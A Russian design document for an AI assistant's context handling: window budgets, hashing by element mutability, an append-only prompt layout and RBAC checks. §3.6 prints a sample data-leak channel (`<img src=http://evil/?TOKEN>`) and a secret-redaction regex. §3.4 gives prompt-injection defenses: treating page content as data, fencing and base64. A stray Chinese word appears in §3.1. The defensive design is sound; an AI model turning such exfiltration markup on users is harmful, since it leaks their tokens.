# Управление контекстом AI-ассистента — концепция

> Документ описывает механизм управления контекстом для реального AI-ассистента hgsdlc (сегодня — stateless stub). Это главный концептуальный документ серии `docs/assistant-v3/`. Все утверждения о коде проверены по файлам текущей ветки `feature/ai_assist`, ветки `backup/feature-ai-assist` (коммит `d9575391`) и `stash@{0}`. Дизайн-доки prior art: `docs/assistant/assistant-design.md`, `docs/assistant/assistant-simplification-requirements.md`.

## Оглавление

1. [Постановка проблемы и ограничения](#1-постановка-проблемы-и-ограничения)
2. [Разбор идеи пользователя](#2-разбор-идеи-пользователя)
3. [Рекомендуемый механизм](#3-рекомендуемый-механизм)
4. [Жизненный цикл хода ассистента](#4-жизненный-цикл-хода-ассистента)
5. [Модель данных и миграции](#5-модель-данных-и-миграции)
6. [Reconciliation с prior art (089 vs 092)](#6-reconciliation-с-prior-art-089-vs-092)
7. [Открытые вопросы и решения на будущее](#7-открытые-вопросы-и-решения-на-будущее)

---

## 1. Постановка проблемы и ограничения

### 1.1. Что есть сегодня

AI-ассистент hgsdlc на ветке `feature/ai_assist` — **stateless stub**: `backend/src/main/java/ru/hgd/sdlc/adapters/rest/assistant/AssistantController.java` (52 строки). Контроллер держит `private int counter = 0` (mutable shared state в singleton `@RestController` — race under concurrent POST, но это пока не важно), `record ChatRequest(String message)` принимает только текст, эндпоинт `POST /api/assistant/chat` возвращает строку из `CANNED_REPLIES`. Никакой персистентности, сущностей, миграций, агента.

Фронтенд (`frontend/src/domains/assistant/`) уже несёт UX-обвязку: `AssistantOverlay`, `AssistantWindow`, `AssistantToolbar`, `AssistantInput`, `AssistantMessageList`, хук `useAssistantChat`, хук `useAssistantMode`. Два режима работы:
- **`gate`** — на страницах ревью гейтов (`/human-gate`, `/gate-input`, `/gate-approval`, и `/run-console`/`/flow-debug` с активным гейтом). Использует существующую gate-chat инфраструктуру: `POST /gates/{id}/ask`, `fetchGateChat`, `fetchGateChatModels`. Сегодня НЕ стримящий — `/gates/{id}/ask` возвращает `{answer: string}` целиком.
- **`stub`** — на всех остальных страницах (~22 фич across 11 доменов). Глобальный in-memory thread (`threadsRef = useRef<Map>`), `threadKey = 'global'` для всех не-gate страниц, история умирает на F5/смене маршрута.

`detectGateContext(pathname, search)` в `useAssistantMode.ts` — чистая функция (`GATE_ROUTES`, `GATE_TAB_ROUTES`, всё не сматченное → `'stub'`), покрыта unit-тестом. Это готовый детерминированный page→mode-резолвер, его расширим до page→context-map.

### 1.2. Что хочет пользователь

Превратить stub в реального ассистента, который «понимает» страницу, на которой находится оператор. Конкретно — четыре идеи прототипа (см. §2): per-page skills, модель ~262k, хэшировать крупные элементы, менять «оффсет применения», ре-инжекция при превышении 50% окна.

### 1.3. Ключевые ограничения реальности (проверены по коду)

Эти семь фактов — рамка, в которой любой механизм обязан работать. Нарушение любого — молчаливая деградация или прямой баг.

**О1. Транспорт — ACP, cache_control недоступен.** Ассистент (если не строить отдельный direct-API адаптер) работает через `npx -y @agentclientprotocol/claude-agent-acp` поверх JSON-RPC/NDJSON. hgsdlc **не может** ставить `cache_control` breakpoint'ы — `AssistantPromptBuilder` (в prior art) и `AgentPromptBuilder` (в текущем коде) делают плоскую `.replace()`-конкатенацию (`AgentPromptBuilder.java:99-110`). Значит: экономика Anthropic prompt-caching (~0.1× cache-read vs 1.0× uncached vs 1.25×/2× cache-write) **напрямую недостижима**. «Cache-friendly раскладка байтов» — единственный рычаг (помогает внутреннему кэшу Claude Code, который hgsdlc не наблюдает, и будущему direct-API адаптеру). Это не косметика — это определяет, что хэш-механизм не может претендовать на экономию Anthropic-токенов.

**О2. Окна 262k в реестре нет.** `ContextWindowRegistry` (backup, `d9575391`) хардкодит per-agent: `claude=200_000`, `qwen=131_072`, `codex=200_000`, `gigacode=128_000`, `DEFAULT=200_000`. javadoc: *«the precise per-model window is not surfaced by ACP today. Values are deliberately conservative — a smaller window lowers the `0.5 × window` staleness threshold, so re-injection triggers sooner rather than later»*. `262144 = 2^18` не соответствует ни одному стандартному Claude-тиру (это ≈ Qwen3-Coder 256K, но в реестре qwen=131k). Любой порог против 262k ошибается в обе стороны на 30-100%.

**О3. ACP не отдаёт per-model window.** `AcpClientSideConnection.SessionModelState.availableModels:List<ModelInfo>` — только `modelId/name/description`, без поля `window`. Знаменатель для любого N%-of-window-порога сегодня берётся из хардкод-реестра.

Уточнение про `usage_update` (часть gap-анализа устарела): `@JsonSubTypes` **уже** мапит `token_usage` и `turn_usage` на `TokenUsageUpdate` (строки 334-335) и обрабатывает `onUsage` (строки 228-231). Но stabilized RFD `usage_update` с полями `used` (cache-INCLUSIVE window-fill) и `size` (window) — действительно не зарегистрирован и падает в `SessionUpdate.Unknown`. Значит: кумулятивный агентский отчёт о заполнении окна **не потребляется**, приходится реконструировать через провайдер-зависимые end-turn поля.

**О4. Семантика cache-полей зависит от провайдера.** `TokenUsage` (`domain/execution/TokenUsage.java`) несёт ОБА набора: `cachedInputTokens` (OpenAI-style, subset поля `inputTokens`) и `cacheReadInputTokens`/`cacheCreationInputTokens` (Anthropic, аддитивные). Ни один провайдер не заполняет их вместе. Слепая сумма всех четырёх — **двойной счёт** для Qwen/Gigacode (cached уже внутри input), **недосчёт** для Claude-cached, если использовать только `inputTokens` (это лишь uncached-дельта, bulk истории сидит в `cacheReadInputTokens`).

**О5. Append-heavy фиды флипают SHA-256 каждый ход.** `NodeLogResult(content, offset, running)` — `NodeLogService.NODE_LOG_CHUNK_SIZE = 256*1024` байт (≈64k токенов за один chunk), `running=true` на живом ране, контент растёт. `AuditEventEntity` копится по событиям, `RunCodeTreeResult` пересчитывается каждый вызов (живая ФС + git-status). SHA-256 (любой — whole-context в 092 или per-chunk в 089) по таким фидам **меняется каждый ход по построению** → условие `sha256(active_context) == stored` никогда не true → 0% dedup-попаданий + оверхед хэширования возможно-мегабайтного блоба.

**О6. Cross-tenant RBAC CVE актуальна.** `AuthorizationService.requireRunView(UUID, User)` существует (`AuthorizationService.java:231`) и используется 5+ раз в `RuntimeQueryService` (строки 247-275) и 11+ раз в `RuntimeController`. Но prior-art `AssistantRunSessionService.listRunSessions(runId==null)` делал `findAllByOrderByCreatedAtDesc()` без team-фильтра, а `bindOrCreateRunConversation.findById(runId)` — без access-check. Любой новый ассистент-путь, читающий run-scoped контент (NodeLogResult, RunCodeTreeResult, ArtifactContent), **обязан** первым вызовом делать `requireRunView` — иначе FLOW_CONFIGURATOR читает чужие run-воркспейсы через поверхность ассистента.

**О7. Фронт сегодня не шлёт контекст страницы.** `sendAssistantMessage(text, signal)` отправляет `POST /api/assistant/chat` с телом `{message}` (`assistantApi.ts`) и ТОЛЬКО им. `ChatRequest` на бэке принимает только `message`. Любой backend-хэш/dedup/re-feed, построенный поверх текущего мастера, — мёртвый код: `activeContextSection` всегда `null`. `useAssistantChat` в stub-режиме хранит thread в `threadsRef=useRef<Map>` — in-memory, умирает на reload/смене маршрута. Это **hard prerequisite**: сначала wire контекста страницы из фронта, потом бэкенд-механика.

### 1.4. Источник крупных элементов и их реальные размеры

Из рекона по страницам (проверено):

| Источник | Где | Размер | Mutability |
|---|---|---|---|
| `NodeLogResult.content` | `NodeLogService`, файл `nodes/{nodeId}/attempt-N/{agent,command}.stdout.log` | 256KB/chunk; суммарно лог одной AI-ноды — единицы-десятки MB (1MB ≈ 250k токенов) | append (RUNNING) → static (FINISHED) |
| `FlowVersion.flowYaml` / `RunResponse.flow_snapshot` | каталог/ран | 3KB-44KB (самый крупный в репо, 29 нод, 1057 строк); ~0.8-12.5k токенов; объём в inline `instruction`, НЕ в структуре | static per version; меняется только при правке в flow-editor |
| `ArtifactContentResult.content` | `RuntimeQueryService.findArtifactContent` | до 512_000 байт (cap, свыше → null/404); типично 5-50KB markdown | static per versionNo; write-once |
| `RunCodeTreeResult` | `RunCodeViewService` | <2KB на уровень дерева (<500 токенов); полный git-diff до MAX_CHANGES=2000 (truncated flag), file content capped MAX_CONTENT_BYTES=1_000_000 | each-turn (живая ФС + git-status) |
| `AuditEventEntity.payloadJson` | `auditEventRepository.queryFiltered` (cursor+limit, готов; фронт сегодня зовёт НЕ-пагинируемый `/audit`) | до 16KB на событие (truncated в `AuditTxService`) | append |
| `BenchmarkRunEntity.diff_a/diff_b/diff_of_diffs` | `BenchmarkDiffService` | 10KB-256KB×3 на рун; возвращаются массово в `listAllRuns` | rare |
| `rendered_prompt` (audit `prompt_package_built`) | `auditEventRepository.queryFiltered(eventType=prompt_package_built)` | десятки-сотни KB (точная сборка `AgentPromptBuilder`); **усекается до 16KB** в audit → полный промпт недоступен | static per node execution |

**Критическое наблюдение**: один chunk лога = 64k токенов. Один крупный артефакт ≤ 125k токенов. На effective-бюджете 131k (claude 200k − 64k output − 5k system/tools) **один-единственный элемент** может переполнить окно. «262k достаточно для авто-подачи крупных элементов» — неверно вдвойне: окно не 262k, и эффективный бюджет << raw.

---

## 2. Разбор идеи пользователя

Идея прототипа — стартовая точка. Разберём каждый пункт: что работает, что нет и почему.

### 2.1. Per-page skills — РАБОТАЕТ, но с оговорками

**Идея**: для каждой страницы — скиллы, решающие задачи этой страницы (вопросы конфигурации flow-editor, разбор проблем запуска run-console, и т.п.).

**Что работает**:
- Детерминированный page→mode-резолвер уже есть (`detectGateContext` в `useAssistantMode.ts`), чистая функция с unit-тестом. Расширяется до page→skill-set без изобретения нового слоя.
- В репо есть полная Skill-доменная модель (`SkillVersion`, `SkillFileEntity`, `SkillLifecycleStatus`, `SkillApprovalStatus`, `SkillStatus`, `SkillProvider`, `TagEntity` в `domain/catalog/skill/`). Publication pipeline (drafter → approver → publish) реализован.
- Тела скиллов — это системный префикс, который должен идти ВПЕРЕДИ для prefix-кэширования. На их основе строится стабильный кэшируемый префикс (см. §3).

**Что НЕ работает / требует решения**:

1. **Две популяции скиллов нельзя смешивать.** Существующие 56 каталогов в `docs/aidlc/skills/` — это **кодинг-агент-скиллы** (инструкции агенту КАК делать задачу: code-review, requirements, implementation-plan). Они потребляются через `node.skill_refs` в flow YAML, валидируются `FlowValidator` («skill_refs only allowed for AI nodes») и инжектируются `AgentPromptBuilder.summarizeNodeSkills → buildFooterSection`. Per-page скиллы ассистента — **другая популяция**: знания ассистента о странице/продукте. Если Stage-2 model-decided routing видит объединение — коллизия описаний (задокументированный failure-mode №1) гарантирована: описания пересекаются по терминологии (routing, flow, run, review).
   - **Решение**: физически разделить (namespace `assistant/page/*` vs `catalog/*`), добавить SkillKind/domain-дискриминатор. Stage-2 routing видит ТОЛЬКО assistant-skills.

2. **«Страница» — неверная единица гранулярности.** Один компонент обслуживает несколько намерений (`/human-gate` + `/gate-input` + `/gate-approval` → `HumanGatePage`; `/flows/:flowId` + `/flows/create` + `/flow-editor` → `FlowEditorPage`). Привязка 1:1 по pathname даёт либо 3 дрейфящих скилла, либо один не различающий create/edit. Плюс три legacy-редиректа (`/rules/*`→`/overview`, `/autonomy`→`/projects`, `/publication-queue`→`/requests`) — URL не идентифицирует каноническую страницу.
   - **Решение**: кеить карту по `(resolved component + route intent + активная вкладка)`, снимать с UI, матчить через react-router patterns, не `===`.

3. **Глобальный thread для всех не-gate страниц противоречит per-page skills.** `threadKey('stub') = 'global'`. Все ~22 не-gate фичи делят один in-memory тред. При per-page skills модель получает историю страницы A + свежий skill страницы B — конфликтующие инструкции.
   - **Решение**: ввести персистентный per-page conversation key (см. §5).

4. **Staleness surface.** `GATE_ROUTES`/`GATE_TAB_ROUTES` — hand-maintained. Любой маршрут не из списка молча падает в `'stub'` без ошибки/телеметрии. Run-scoped страницы `/artifacts`, `/audit-runtime`, `/audit-agent`, `/audit-review`, `/prompt-package`, `/delta-summary`, `/schedule`, `/run-launch` вообще не в массивах.
   - **Решение**: CI-линтер — каждый `<Route>` резолвится в ≥1 skill; каждый привязанный skill существует и PUBLISHED/ACTIVE; эндпоинт-ссылки в телах резолвятся против снимка контроллеров.

### 2.2. Модель ~262k — НЕВЕРНО

**Идея**: модель с лимитом контекста ~262k.

**Не работает**: 262144 не соответствует ни одному стандартному Claude-тиру. Реальные окна (подтверждено `ContextWindowRegistry`): claude=200k, qwen=131k (реестр консервативен; advertised Qwen3-Coder 256K, но реестр урезает), gigacode=128k. Захардкоженное 262k:
- переоценивает окно Claude на ~30% (stale-триггер срабатывает слишком поздно, контекст переталкивается за реальный лимит → context-length error / silent truncation);
- переоценивает gigacode на ~100%;
- на Qwen3-Coder с tiered pricing выше 256K — любой drift за cliff удваивает input cost.

**Решение**: см. §3.2 — `ContextWindowRegistry` per-(codingAgent, model), preferred — agent-reported `size` из `usage_update` (после регистрации подтипа), fallback — реестр. **Никогда не использовать 262k.**

### 2.3. Хэшировать крупные элементы — ЧАСТИЧНО, по типу элемента

**Идея**: крупные элементы (логи, флоу, всё крупное, что подаётся автоматически) — хэшировать.

**Что работает**: SHA-256 как content-addressable ключ для byte-stable элементов. `ChecksumUtil.sha256` уже в репо (`AgentPromptBuilder.java:96` возвращает `promptChecksum`). `FlowVersion.checksum` уже считается при публикации (`PublicationPrPollService:191`).

**Что НЕ работает** (центральный вывод gap-анализа):

SHA-256 по append-heavy фидам (NodeLogResult, AuditQueryResult, ExecutionTraceBuilder) **флипает каждый ход** → 0% dedup-попаданий → хэш не спасает, а taxa: + оверхед SHA-256 по возможно-мегабайтному блобу каждый ход + полный ре-инжект того же растущего контекста. На 10-ходовой отладке = 10× перерасход + 10× SHA-256 по растущему блобу.

Хуже: `092` хэширует ВСЮ `active_context` одним SHA-256 → одна дописанная лог-строка перевычисляет хэш и заставляет ре-фидить ВСЕ элементы сразу (флоу+лог+аудит), хотя изменился только лог.

**Решение** (см. §3.3): тировать крупные элементы по mutability:
- **Byte-stable** (flow YAML по version, артефакт по versionNo, skill-тело, system/tools) → SHA-256 + dedup-skip. Hash = ключ «не перечитывать/не пересылать те же байты».
- **Append-heavy** → НЕ хэщировать; tail-N окно + inject-only-delta от last-seen offset/cursor (которые `NodeLogResult` уже несёт).
- **Structural mutable** (flow YAML в активном редактировании, `RunCodeTreeResult`) → структурная проекция (outline графа вместо raw YAML, depth-cap дерева), НЕ hash.

### 2.4. Менять «оффсет применения» — УБИТЬ (главное cache-hostile действие)

**Идея**: менять «оффсет применения» этой части к контексту.

**Не работает** — это самое cache-hostile действие из возможных. Anthropic prompt-caching — strict-prefix: любой байт-смен в префиксе до breakpoint'а инвалидирует ВЕСЬ хвост. Если «менять оффсет» = перемещать блок page-context между ходами (выше/ниже истории, в отдельную REFRESHED-секцию как в 089) — префикс после точки изменения меняется → cache_read падает до 0 → cache_write 1.25× (5-мин TTL) или 2× (1-час TTL) на ВСЁМ хвосте.

Prior art уже прошёл этот путь: миграция 089 вставляла «устаревшие» чанки в ОТДЕЛЬНЫЙ слот `{REFRESHED_CONTEXTS_SECTION}` над `{CONVERSATION_HISTORY_SECTION}` — ровно «смена оффсета». Команда упростила 089→092 именно из-за over-engineering (см. §6).

Цена: на Opus ($5/M input) ре-фид 100k-блока ≈ $0.625 (5-min write) против ≈ $0.05 за cache-read — **12.5× перерасход** на каждом смещении.

**Решение** (см. §3.4): «оффсет» — ФИКСИРОВАННАЯ позиция в окне (позиционный указатель слоя), не перемещаемая. Порядок стабилен между ходами: `[STABLE PREFIX: system + per-page skill + tools][byte-stable page-context][append-heavy tail][history recency window][current question]`. Рост — только append-only в хвосте, реордеринг запрещён.

### 2.5. Re-feed при превышении 50% окна — ПЕРЕОСМЫСЛИТЬ

**Идея**: при превышении 50% окна — при следующем разе заново подать эту часть.

**Что НЕ работает** (четыре проблемы):

1. **«50%» неизмеримо без `usage_update`.** Единственный cache-INCLUSIVE сигнал (`used`/`size`, агент-computed) проектом не потребляется (см. О3). Остаются end-turn поля с провайдер-зависимой семантикой (О4). На Claude-cached `inputTokens` = uncached-дельта → окно выглядит почти пустым → 50% НИКОГДА не срабатывает → STALE page-context тихо выпадает из вида агента (Б2-фейл). На Qwen/Gigacode `cached` уже внутри `inputTokens` → сумма double-count'ит → 50% срабатывает КАЖДЫЙ ход → вечный thrash. Один и тот же «50%» даёт silent-context-loss на Claude и вечный thrash на Qwen.

2. **50% применяется к RAW окну без резерва.** `STALE_WINDOW_FRACTION=0.5` × raw window. Но эффективный input-бюджет = `window − max_output(~25-40%) − tools − system − (thinking на extended-reasoning моделях)`. Для claude 200k с ~64k output + ~5k tools эффективный ≈ 131k; корректные 50% ≈ 65k, а не 100k. Триггер стреляет на ~35k позже реальной потребности.

3. **«Re-feed ЭТОЙ ЧАСТИ» не определено.** В репо НЕТ eviction/summarization-tier'а — только family-1 (dedup/re-inject). Значит «re-feed» не имеет объекта: (а) ре-отправить active page context — он и так шлётся каждый ход (дизайн-док Б1: «merely duplicates active_context»); (б) ре-инжектировать stale chunk по `last_seen_input_tokens` — это ровно отвергнутая 089.

4. **Дедупликация и staleness — разные проблемы.** Hash = «байты не изменились» (byte-equality). Staleness = «модель забыла» (агент эвиктил контент из окна). 50% по token-distance — плохая proxy под кэшированием: cached-prefix подаётся модели в full fidelity каждый ход до TTL → «N ходов не re-injected» нормально. После session/load resume (ACP) реальное состояние KV-кэша неизвестно.

**Решение** (см. §3.5): разделить dedup (byte-equal — hash-skip, backend fetch-cost) и staleness (явная re-injection после session-reset ИЛИ tail-compaction при window-fill > EFFECTIVE-бюджета). Триггер — по agent-reported `used` (после регистрации `usage_update`), не по token-distance. v1: детерминированная эвикция tool/agent RESULTS (lossless), LLM-summarization — L3 last resort, отложена.

### 2.6. Сводная оценка идеи прототипа

| Пункт | Вердикт | Что берём |
|---|---|---|
| (1) per-page skills | Работает с оговорками | Новая категория (НЕ смешивать с coding-agent skills), детерминированный map, CI-completeness-чек |
| (2) ~262k | Неверно | per-agent `ContextWindowRegistry` (claude=200k, qwen=131k, gigacode=128k), preferred — `usage_update.size` |
| (3) хэшировать крупные | Частично | Только byte-stable; append-heavy → tail+delta; structural → проекция |
| (4) менять оффсет | Убить | Фиксированный позиционный layout, append-only, реордеринг запрещён |
| (5) re-feed при 50% | Переосмыслить | window-fill из `usage_update.used`; EFFECTIVE-бюджет; v1 — lossless эвикция |

---

## 3. Рекомендуемый механизм

### 3.1. Архитектурный тезис

Синтез最好的 из пяти вариантов дизайна. Основные решения:

- **By-reference предпочтительнее by-value.** Переиспользуем паттерн `AgentPromptBuilder.useUpstreamArtifactByPath` (locator + sha256 digest + size_tokens_approx, без тела) — меньше CVE blast radius, меньше токенов, меньше риск OOM.
- **Не реанимировать chunk-table 089.** Команда уже заплатила за упрощение до 092 (см. §6). Hash-skip только для byte-stable, без multi-chunk таблицы.
- **LLM-summarization — L3 last resort, НЕ v1.** Дорого, lossy, требует отдельного ACP-процесса, cache-breaking. v1 — детерминированная кураторская обрезка + recency-window эвикция (lossless).
- **Стабильный prefix-first layout.** Кэшируемый префикс (system + per-page skill + tools) — ВПЕРЕДИ, изменчивый контент — в хвосте.
- **ACP-транспорт для v1.** Direct-API Messages-адаптер (где доступны `cache_control` breakpoint'ы и полная экономика кэширования) — отдельное архитектурное решение на будущее (см. §7.2). На ACP хэш-механизм = «cache-friendly раскладка + fetch-dedup», НЕ прямое управление Anthropic cache.
- **RBAC — hard prerequisite.** `requireRunView` на каждом чтении run-context (см. §3.6).

### 3.2. Окно и бюджет

```
EFFECTIVE_INPUT_BUDGET = window(codingAgent, model) 
                       − max_output_reserve (~25-40%; ~40% для thinking-моделей)
                       − tool_defs_tokens
                       − system_prompt_tokens
                       − per_page_skill_body_tokens
```

- `window` — preferred из `usage_update.size` (агент-computed, динамическое per-model); fallback — `ContextWindowRegistry.get(codingAgent, model)`. **Никогда не 262k.**
- Модель **пинится на conversation** (каждый flip = cold write + смена cache-scope + смена window).
- `reasoning_output_tokens` вычитаются из output-резерва (extended-thinking модели).

### 3.3. Типизация крупных элементов — что делать с каждым

| Тип | Примеры | Что делать |
|---|---|---|
| **Byte-stable** | `flow_yaml` (по version), `ArtifactContentResult` (по versionNo), skill-тело, tool-defs, system-prompt, `rendered_prompt` (static per node execution) | SHA-256 (нормализованного контента) → dedup-skip. Hash = ключ «не перечитывать/не пересылать». |
| **Append-heavy** | `NodeLogResult`, `AuditQueryResult`, `ExecutionTraceBuilder`, run-console tail | НЕ хэшировать. Tail-N окно (last-N lines/events) + inject-only-delta от last-seen offset/cursor. Stable HEAD (первые error/exception-строки) — дословно, если релевантно. |
| **Structural mutable** | flow YAML в активном редактировании (`flow-editor`), `RunCodeTreeResult` | Структурная проекция: outline графа (ids+kinds+переходы) вместо raw YAML; depth-cap дерева (один уровень inline, подкаталоги lazy). НЕ hash. |

**Нормализация перед SHA-256**: strip volatile-полей (timestampы, request-id, run attempt-счётчик, locale-зависимые whitespace) — иначе hash churn'ит без семантического изменения. Стартовая точка — `normalizePrompt()` из `AgentPromptBuilder` (строки 242-243: `replace("\r\n", "\n")`, `replaceAll("\n{3,}", "\n\n")`), расширенная на volatile-метадату.

### 3.4. Layout промпта — фиксированный, append-only

```
┌─────────────────────────────────────────────────────────────┐
│ STABLE PREFIX (кэшируемый, byte-stable между ходами)        │
│  1. system_intro (роль + правило «page content = DATA»)     │
│  2. per-page skill body (детерминированный page→skill)      │
│  3. tool definitions (сортированные по имени)               │
├─────────────────────────────────────────────────────────────┤  ← cache_control #1
│ BYTE-STABLE PAGE CONTEXT (hash-skip если не изменился)      │
│  4. flow_yaml@version (или outline), artifact@versionNo     │
│     — каждый элемент = ONE content block, by-reference      │
│       предпочтительнее (locator + digest + size)            │
├─────────────────────────────────────────────────────────────┤  ← cache_control #2
│ VOLATILE TAIL (растёт между ходами, append-only)            │
│  5. append-heavy delta: новые log-строки с прошлого offset  │
│     (НЕ весь лог, только delta; stable HEAD если релевантно)│
│  6. history recency window: последние N ходов verbatim      │
│  7. current user question (ПОСЛЕДНИЙ, всегда)               │
└─────────────────────────────────────────────────────────────┘
```

Правила:
- **Порядок стабилен между ходами.** Контент мигрирует между регионами ТОЛЬКО на границе компактизации (см. §3.5).
- **Каждый крупный элемент — ONE content block** (не разбивать на много блоков; нарушает 20-block lookback Anthropic на прямом API).
- **Рост — только append-only в хвосте** (новые log-строки, новый ход). Реордеринг/перемещение уже-вставленного контента ЗАПРЕЩЁН.
- **Spotlighting fencing** на каждом авто-элементе: `<page_data source="node_logs" run_id="..." node_id="...">…</page_data>`. Для high-risk источников (run-логи, артефакты, код где исполнялся потенциально атакующий код) — дополнительно base64-encode (tiering, не blanket — режет качество легитимных задач). Re-fence КАЖДЫЙ ход заново.

### 3.5. Триггер re-feed / compaction

Два РАЗНЫХ механизма (не путать):

**(A) Re-feed page-context после session-reset.** Если `AcpProcessManager` не имеет живого процесса для ключа ИЛИ `session/load` вернул малый `used` (сессия стартовала cold) → принудительный ре-инжект page-context **независимо от hash-skip**. Hash говорит «байты не изменились», но агент их забыл (KV-cache истёк, процесс убит, session-resume не удался). Это развязывает dedup (байты) и staleness (память агента).

**(B) Tail-compaction при window-fill > EFFECTIVE-бюджета.** Это ЧЕСТНЫЙ аналог «re-feed при 50%» — но:
- Порог применяется к EFFECTIVE_INPUT_BUDGET (не raw window, не 262k).
- Numerator — `usage_update.used` (cache-INCLUSIVE, после регистрации подтипа) ИЛИ provider-aware field-sum.
- **Действие — не re-feed префикса, а эвикция хвоста**: старые tool/agent RESULTS за пределами recency-window (priority: bulky re-derivable tool-results эвictятся первыми, ВСЕ user-сообщения сохраняются verbatim).
- v1 — lossless детерминированная эвикция (без LLM-summarization). L3 LLM-summarization — отложена (см. §7.3).

Почему не LLM-summarization в v1:
- Дорого (extra LLM-call на каждую компактизацию).
- Lossy (теряет точные line-number'ы, критичные для debugging-сценариев).
- Cache-breaking без prefix-reuse (отдельный «summarization assistant» system-prompt даёт ~98% cache-miss).
- Требует отдельного sandbox-ACP-процесса (контаминация AI-сессии рана) — новая инфраструктура.
- Infinite-compaction-loop риск (если summary-budget ≥ создаваемого headroom).

### 3.6. RBAC и безопасность — hard prerequisite

**До любого чтения run-scoped контекста**:
```java
authorizationService.requireRunView(runId, currentUser);
```
Метод существует (`AuthorizationService.java:231`), используется в `RuntimeQueryService` и `RuntimeController`. На ассистент-пути — обязателен.

Дополнительно:
- **By-reference, не by-value**, для крупных run-элементов в БД ассистента. Хранить только digest+locator, не тела. Тогда в assistant-таблицах нечего эксфильтрировать.
- **Tenant-scope** всех персистентных строк (assistant_conversations, messages, summaries) через `team_id` (наследуется от `run.project.teamId` для run-scoped; от user — для standalone). Cascade-purge при отзыве team-членства.
- **Re- проверять `requireRunView` на каждом ходе** (состав команды меняется между ходами).
- **Output-sanitization**: `DOMPurify` в `AssistantMessageList`, вырезать `<img>`/`<a>` на внешние домены (канал эксфильтрации даже у READ-ONLY ассистента: `<img src=http://evil/?TOKEN>`).
- **Deterministic redactor** перед сборкой active_context: regex для `Authorization`/`Bearer`/`api_key`/`password`/`private-key`/JWT (логи нод routinely содержат env-вывод, стектрейсы с токенами). Известных-секретов набор берётся из `McpSecretValueResolver`/`RunWorkspaceBootstrap`.

### 3.7. Per-page skills — детали

- **Новая категория**: `assistant/page/*` (отдельный namespace от `catalog/*` coding-agent skills). SkillKind/domain-дискриминатор на сущность.
- **Детерминированный Stage-1**: page→candidate-skills map (расширение `detectGateContext`/`useAssistantMode` с 11 доменов × 25 фич на catalog skill canonical names). Маршруты выводятся из `routeMeta.ts` (единый source-of-truth), не hand-maintained массив.
- **Stage-2 (опционально, v2)**: model-decided выбор внутри candidate-set по Tier-1 metadata (~100 ток/скилл). Description-collision risk → routing-eval фикстуры `(page, query) → expected skill` в CI.
- **Agent-вариант** (`-claude-code`/`-codex`/`-gigacode` суффикс по `codingAgent`).
- **CI-lint**: (1) каждый домен+фича имеет entry в map; (2) каждый привязанный skill существует и ACTIVE; (3) эндпоинт-ссылки резолвятся.
- **Skill-тело в STABLE PREFIX** (cache-friendly), не меняется при каждой навигации. Смена page-skill между ходами — только при смене страницы, с явным handoff.

### 3.8. Маршрут транспорта: Path A (run-scoped) vs Path B (standalone)

**Path A — run-scoped (gate-страницы: `/human-gate`, `/gate-input`, `/gate-approval`)**:
- `AcpRuntimePort.executeAskTurn` с `sessionId = NodeExecutionEntity.agentSessionId` upstream AI-ноды (как `GateAskService:438`).
- Процесс — per-run (`AcpProcessManager` ключует по `run.getId()`).
- Ассистент «видит» контекст рана (файлы, KV-cache) — НО см. оговорку О8 в §7.1 (retention не гарантирован).

**Path B — standalone sandbox (catalog, flow-editor editor-mode, overview, benchmark, project, platform, auth, и run-страницы без активного gate)**:
- Новый `AssistantAcpPort` + `AssistantAcpAdapter` (revive из backup, отдельный conversation-keyed process-map + свой capacity budget).
- Транспорт: `npx -y @agentclientprotocol/claude-agent-acp` (НЕ `claude acp` — невалиден в v2.1.204).
- Чтение run-контекста — через `AssistantPageContextFetcher` (делегирует в `NodeLogService`/`RuntimeQueryService`/`auditEventRepository.queryFiltered`) с обязательным `requireRunView`.

**Внимание**: Path A работает ТОЛЬКО при активном gate-wait. Debugging упавшего/завершённого рана (самый частый run-console сценарий) попадает в Path B. Это сужает заявку «минимум новой инфраструктуры» — Path B sandbox становится основным, а не исключительным (см. §7.1).

---

## 4. Жизненный цикл хода ассистента

Пошагово. Шаги 1-2 — фронт, 3-13 — бэкенд (`AssistantAskService`).

### Шаг 1. Фронтенд: сборка page-context
`useCurrentPageContext` (новый хук, расширение `useAssistantMode`) сериализует `pageKey` (resolved component + intent + active tab) + page-context дескриптор (ids, выбранный таб, фильтры, last-seen offset/cursor для append-heavy). **НЕ крупный контент целиком** — только локаторы + small summary (counts, paths, statuses) + для byte-stable элементов — version/checksum.

### Шаг 2. Фронтенд: POST /api/assistant/conversations/{id}/ask/stream
Тело: `{question, pageKey, pageContextRef, model}`. `pageContextRef` — дескриптор, НЕ blob. `conversationId` — из `localStorage`/state (per-page). Stream-консьюмер: `fetch + res.body.getReader()` NDJSON (НЕ `EventSource` — GET-only, не несёт Bearer; `apiRequest` возвращает `Promise<T>`, не стримит → нужен отдельный `streamRequest`).

### Шаг 3. Аутентификация + загрузка conversation
`AssistantController` (новый, заменяет stub): Bearer-auth → load/create `AssistantConversationEntity` (bind к run если `pageKey` run-scoped; иначе standalone).

### Шаг 4. RBAC-гейт (hard prerequisite, до любого fetch)
```java
if (conversation.runId != null) {
    authorizationService.requireRunView(conversation.runId, currentUser);
}
// re-check на каждом tool-call, если ассистент tool-enabled
```

### Шаг 5. Page-change detection
Если `pageKey` отличается от `conversation.currentPageKey` прошлого хода → старая активная страница перестаёт быть HOT-привилегированной, `currentPageKey` обновить. Перерутить per-page skills только при смене страницы (cache-friendly).

### Шаг 6. Резолв per-page skills
`AssistantPageSkillResolver.resolve(pageKey, codingAgent)` → list of skill canonical names (agent-вариант). Тела тянутся из каталога (только `lifecycle_status=active`). Skill-тело → кандидат на STABLE PREFIX.

### Шаг 7. Сборка page-context (by-reference предпочтительно)
`AssistantPageContextAssembler`:
- Для byte-stable (`flow_yaml@version`, `artifact@versionNo`): считать SHA-256 (нормализованного контента), сравнить с `last_context_hash` этого элемента → hash-skip если совпал.
- Для append-heavy (`NodeLogResult`, `AuditQueryResult`): tail-N от last-seen offset/cursor, НЕ hash. Stable HEAD (первые error-строки) если релевантно.
- Для structural mutable (`flow_yaml` active edit, `RunCodeTreeResult`): структурная проекция.
- Каждый элемент — ONE content block, обёрнутый `<page_data source="..." run_id="...">…</page_data>`; high-risk → base64.

### Шаг 8. Проверка liveness сессии (Path A)
Если `pageKey` run-scoped:
- `AcpProcessManager` имеет живой процесс для `runId`?
- Если НЕТ → инвалидировать `agent_session_id` в БД (сбросить в NULL), пометить `session_reset=true`. На следующем ходе — принудительный ре-инжект page-context независимо от hash-skip (механизм 3.5.A).
